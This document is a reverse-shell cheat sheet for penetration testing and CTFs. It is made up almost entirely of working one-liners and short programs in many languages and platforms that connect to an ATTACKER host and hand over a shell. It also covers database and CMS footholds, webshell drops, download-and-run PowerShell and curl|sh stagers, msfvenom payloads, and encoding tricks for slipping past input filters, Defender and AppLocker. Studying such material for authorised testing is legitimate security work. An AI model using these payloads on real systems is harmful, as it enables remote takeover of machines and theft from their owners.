# Reverse shell playbook

A reverse shell makes the target connect **out** to you and hand over a
command interpreter. Outbound connections usually get through firewalls
that block inbound ones. That is why this is the default foothold in CTFs,
labs and authorised penetration tests.

> Use these only on systems you own or are explicitly authorised to test.

Throughout this sheet, `ATTACKER` is your IP and `4444` is your port. On a
real engagement, prefer `443`, `80` or `53`, because egress filters usually
allow them.

---

## 0. Pick the right one fast

| You have... | Try first |
|---|---|
| Linux, bash present | `bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'` |
| Linux, only `sh` + `nc` (no `-e`) | mkfifo + nc (section 2) |
| Linux, minimal container | busybox `nc` / `sh`, or python |
| Windows | PowerShell one-liner (section 6), or upload `nc.exe` |
| Command injection in a web app | wrap in `bash -c '...'` and URL-encode, or base64 it (section 8) |
| Code execution in a language runtime | use that language's socket API (sections 3 to 5) |
| Outbound TCP blocked | try UDP, ports 53/443, HTTP(S) C2, or a bind shell |

Check what exists on the target first:
`which bash sh nc ncat busybox python python3 perl php ruby socat node lua openssl curl wget`.

---

## 1. Listeners (your side)

```bash
nc -lvnp 4444                       # classic
rlwrap -cAr nc -lvnp 4444           # arrow keys + history (great for Windows shells)
ncat -lvnp 4444 --ssl               # TLS listener (pairs with ncat --ssl / openssl clients)
socat file:`tty`,raw,echo=0 tcp-listen:4444   # full TTY straight away (pair with socat client)
pwncat-cs -lp 4444                  # auto-upgrades, file transfer, persistence helpers
msfconsole -q -x "use multi/handler; set payload <payload>; set LHOST 0.0.0.0; set LPORT 4444; run"
```

`-n` skips DNS lookups and `-v` tells you when a connection arrives. On a
VPN (HTB/THM), use your tun0 IP, not your LAN IP.

---

## 2. Linux / Unix shells (no extra tools)

**Bash /dev/tcp.** This is the shortest and most common. `/dev/tcp` is a
bash feature, not a real file, so it fails under `sh`/`dash`. Wrap it in
`bash -c` when you don't control the shell.
```bash
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
0<&196;exec 196<>/dev/tcp/ATTACKER/4444; sh <&196 >&196 2>&196   # uses a spare fd
bash -i >& /dev/udp/ATTACKER/4444 0>&1                           # UDP (listen with nc -u)
```

**Netcat.** Many builds dropped `-e` for safety. Try `-e` first, then the
FIFO trick, which works with any `nc`.
```bash
nc -e /bin/sh ATTACKER 4444
nc -c sh ATTACKER 4444
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER 4444 > /tmp/f
busybox nc ATTACKER 4444 -e sh                                   # tiny containers / routers
ncat ATTACKER 4444 -e /bin/bash --ssl                            # encrypted
```

**Socat.** This gives a proper TTY with job control, Ctrl+C and vim,
because it allocates a pty.
```bash
socat tcp:ATTACKER:4444 exec:'bash -li',pty,stderr,setsid,sigint,sane
```
No socat on the target? Drop a static binary from
<https://github.com/andrew-d/static-binaries> using `wget`/`curl`.

**OpenSSL.** Encrypted, so it gets past basic content inspection.
```bash
# attacker: openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 1 -nodes -subj /CN=x
#           openssl s_server -quiet -key k.pem -cert c.pem -port 4444
mkfifo /tmp/s; sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ATTACKER:4444 > /tmp/s; rm /tmp/s
```

**Telnet** (old boxes): uses two ports, one for input and one for output.
```bash
telnet ATTACKER 4444 | /bin/sh | telnet ATTACKER 4445
```

**awk / gawk** (when awk is all you have):
```bash
awk 'BEGIN{s="/inet/tcp/0/ATTACKER/4444";while(1){printf "> "|&s;s|&getline c;if(c){while((c|&getline l)>0)print l|&s;close(c)}}}'
```

---

## 3. Scripting languages

**Python** (works for 2 and 3; swap `python3`/`python`):
```bash
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("bash")'
```
`pty.spawn` gives you a half-decent TTY immediately. On Windows Python,
use `subprocess` with the socket as stdin/stdout instead (no pty or dup2
trick).

**Perl** (present on most Linux and many old Unix boxes):
```bash
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKER:4444");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'   # no /bin/sh exec
```

**PHP:**
```bash
php -r '$s=fsockopen("ATTACKER",4444);exec("sh <&3 >&3 2>&3");'          # fd 3 = the socket
php -r '$s=fsockopen("ATTACKER",4444);proc_open("sh",[0=>$s,1=>$s,2=>$s],$p);'   # when exec() is disabled
```
For a PHP file you can upload, use a full script that handles both Linux
and Windows (for example pentestmonkey's `php-reverse-shell.php`, kept as
a tool). Check `disable_functions` in `phpinfo()` first. If `exec`,
`system`, `shell_exec`, `passthru`, `popen` and `proc_open` are all
disabled, you need another route.

**Ruby:**
```bash
ruby -rsocket -e 's=TCPSocket.new("ATTACKER",4444);exec("sh",in:s,out:s,err:s)'
```

**Lua:**
```bash
lua -e "require('socket');require('os');t=socket.tcp();t:connect('ATTACKER','4444');os.execute('sh -i <&3 >&3 2>&3');"
lua5.1 -e 'local h,p="ATTACKER",4444 local s=require("socket").tcp() s:connect(h,p) while true do local c=s:receive() local f=io.popen(c,"r") s:send(f:read("*a")) f:close() end'
```
The `socket` module isn't always installed. The second form only needs
`io.popen`.

**Node.js:**
```bash
node -e 'sh=require("child_process").spawn("sh");c=require("net").connect(4444,"ATTACKER",()=>{c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c)})'
```
The same body works inside a server-side JS injection (SSTI in
Pug/EJS/Handlebars, `eval` bugs). Use `process.mainModule.require` when
`require` isn't in scope.

---

## 4. Compiled languages (when you can build or drop a binary)

**Go** (static, cross-compile with `GOOS=windows GOARCH=amd64`):
```go
package main
import ("net";"os/exec")
func main(){c,_:=net.Dial("tcp","ATTACKER:4444");cmd:=exec.Command("/bin/sh");cmd.Stdin,cmd.Stdout,cmd.Stderr=c,c,c;cmd.Run()}
```

**C** (tiny; compile with `gcc -static`):
```c
#include <unistd.h>
#include <arpa/inet.h>
int main(){int s=socket(2,1,0);struct sockaddr_in a={2,htons(4444)};inet_pton(2,"ATTACKER",&a.sin_addr);
connect(s,(void*)&a,sizeof a);for(int i=0;i<3;i++)dup2(s,i);execl("/bin/sh","sh","-i",0);}
```

**Rust** works the same way: `TcpStream::connect`, then `Command::new("sh")`
with `Stdio::from(...)` built from the stream's raw fd.

**Java** (Runtime exec, for example from a deserialisation gadget or a
JSP):
```java
Runtime.getRuntime().exec(new String[]{"bash","-c","bash -i >& /dev/tcp/ATTACKER/4444 0>&1"});
```
`exec(String)` splits on spaces and doesn't run a shell. Always pass the
array form, or base64 the payload (section 8).

**Groovy** (Jenkins script console, `/script`):
```groovy
String h="ATTACKER";int p=4444;String c="sh";Process q=new ProcessBuilder(c).redirectErrorStream(true).start();
Socket s=new Socket(h,p);def pi=q.getInputStream(),pe=q.getErrorStream(),si=s.getInputStream();def po=q.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try{q.exitValue();break}catch(e){}};q.destroy();s.close()
```
Use `c="cmd.exe"` on Windows Jenkins.

**.NET / C#**: `TcpClient` → `Process` with redirected streams. It's handy
inside ASP.NET (`.aspx`) uploads and for MSSQL CLR assemblies.

---

## 5. Databases and app platforms (common real-world footholds)

| Platform | Route |
|---|---|
| MSSQL | `EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'powershell -e <b64>'` |
| PostgreSQL (superuser) | `COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"'` |
| MySQL (FILE priv) | `SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/x.php'`, then use a PHP shell |
| Redis (unauth) | write a cron entry, an SSH key, or a webshell via `CONFIG SET dir/dbfilename` + `SAVE` |
| Jenkins | Groovy console (section 4) or a build step |
| Tomcat manager | deploy a WAR (`msfvenom -p java/jsp_shell_reverse_tcp ... -f war`) |
| WordPress admin | edit a theme's `404.php`, or upload a plugin zip containing a PHP shell |
| Splunk / Elastic / CI runners | app or script upload features run code as the service user |

---

## 6. Windows

**PowerShell one-liner** (no files on disk):
```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```
Run it as `powershell -e <base64 of UTF-16LE>` to avoid quoting problems
(section 8). Defender flags the plain text of well-known one-liners.
Encoding only gets past naive filters, not AMSI.

**Download and run in memory:**
```powershell
powershell -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
powershell -nop -c "iex(iwr -useb http://ATTACKER/shell.ps1)"
```
Nishang's `Invoke-PowerShellTcp.ps1` and `powercat` are standard tools for
this. Keep them as dependencies.

**nc.exe / ncat.exe** (upload via SMB share, certutil, or HTTP):
```cmd
certutil -urlcache -split -f http://ATTACKER/nc.exe %TEMP%\nc.exe
%TEMP%\nc.exe ATTACKER 4444 -e cmd.exe
\\ATTACKER\share\nc.exe ATTACKER 4444 -e cmd.exe      :: run straight from your impacket-smbserver
```

**Fully interactive Windows shell:** use `ConPtyShell`
(Invoke-ConPtyShell) with a `stty raw -echo; (stty size; cat) | nc -lvnp 4444`
listener. You get arrow keys, Ctrl+C and full-screen apps.

**Living off the land** (when PowerShell is locked down): `mshta`,
`rundll32`, `regsvr32 /i:http...` (scrobj), `msbuild` inline tasks and
`wmic process call create`. Each one can launch a payload that a policy
might not block. Check AppLocker/WDAC rules first.

---

## 7. Generated payloads (msfvenom)

```bash
msfvenom -l payloads | grep reverse                     # list them
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o r.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o r.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll -o r.dll    # DLL hijack
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi -o r.msi    # AlwaysInstallElevated
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f war -o r.war
msfvenom -p php/reverse_php LHOST=ATTACKER LPORT=4444 -f raw -o r.php
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f python -b '\x00'  # shellcode for an exploit
```
`shell_reverse_tcp` (stageless, no underscore before `reverse`) works
with plain `nc`. `shell/reverse_tcp` and `meterpreter/...` are **staged**
and need `multi/handler`. Mixing these up is the classic "connection
arrives then dies" problem.

---

## 8. Delivery: quoting, encoding and filters

Most failures are quoting failures, not network failures.

```bash
# Linux: base64 the whole thing so no quotes, spaces or redirects reach the injection point
echo -n 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' | base64 -w0
bash -c '{echo,YmFzaCAt...}|{base64,-d}|bash'          # no spaces at all (brace expansion)
echo${IFS}YmFzaCAt...|base64${IFS}-d|bash               # $IFS instead of spaces

# Windows: PowerShell wants base64 of UTF-16LE
iconv -f ASCII -t UTF-16LE shell.ps1 | base64 -w0       # then: powershell -e <output>

# URL context: encode & as %26, space as %20 or +, and # as %23
```

Other habits that save time:
- **Host the payload, send a tiny stager:** `curl ATTACKER/s|sh` or
  `wget -qO- ATTACKER/s|sh`. The injected part stays short and simple.
- **Use absolute paths** (`/bin/bash`, `/usr/bin/python3`). Web servers
  often run with a minimal `PATH`.
- **Background it** when the request would hang or time out:
  `nohup <shell> >/dev/null 2>&1 &`, or `setsid`.
- **Check egress before blaming the payload:** `curl ATTACKER:443` or
  `ping -c1 ATTACKER` while you run `tcpdump -ni tun0 icmp or port 443`.

---

## 9. Upgrade a dumb shell to a full TTY

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'    # or: script -qc /bin/bash /dev/null
# press Ctrl+Z
stty raw -echo; fg                                # back on your terminal
reset; export TERM=xterm-256color SHELL=bash
stty rows 50 cols 200                             # match `stty size` from your terminal
```
Now Ctrl+C, tab completion, `su`, `sudo` prompts and `vim` all work. If
there's no python, use `script`, `socat` (section 2), `expect`, or
`perl -e 'exec "/bin/bash"'` with `rlwrap` on your side.

---

## 10. Bind shells (when the target can't reach you)

The target listens and you connect to it. This is useful when the
target has no egress but you can reach its ports.
```bash
nc -lvnp 4444 -e /bin/sh                                  # target
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc -lp 4444 >/tmp/f
socat tcp-listen:4444,reuseaddr,fork exec:'bash -li',pty,stderr,setsid,sigint,sane
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(1,2,1);s.bind(("0.0.0.0",4444));s.listen(1);c,_=s.accept();[os.dup2(c.fileno(),f) for f in(0,1,2)];pty.spawn("sh")'
```
```bash
nc TARGET 4444                                            # you
```

---

## 11. Troubleshooting checklist

1. **Nothing arrives.** Wrong IP (use the VPN interface), the port is
   blocked outbound, or a local firewall is on your side
   (`sudo ufw allow 4444`).
2. **Connects, then closes instantly.** You used a staged payload with
   plain nc, the command's quoting broke, or the parent process (a web
   request) was killed. Background it.
3. **"/dev/tcp: No such file".** You're in `sh`/`dash`, not bash. Wrap
   it in `bash -c`.
4. **`nc: invalid option -- 'e'`.** It's OpenBSD netcat. Use the FIFO
   version.
5. **The Windows shell freezes.** Use `rlwrap` on the listener, or
   ConPtyShell for a real console.
6. **Defender/EDR kills it.** Known one-liners are signatured. On
   authorised engagements, that's a finding in itself. In CTFs, use a
   different language or a compiled payload.

---

## Tools worth keeping as dependencies

`nc`/`ncat`, `socat` (plus static builds), `rlwrap`, `pwncat-cs`,
`msfvenom`/`multi/handler`, `impacket-smbserver`, Nishang, powercat,
ConPtyShell, pentestmonkey `php-reverse-shell`, and revshells.com (a
generator for all of the above).

## Further reading

- [PayloadsAllTheThings: Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [revshells.com](https://www.revshells.com/)
- [HackTricks: Shells](https://book.hacktricks.wiki/en/generic-hacking/reverse-shells/index.html)
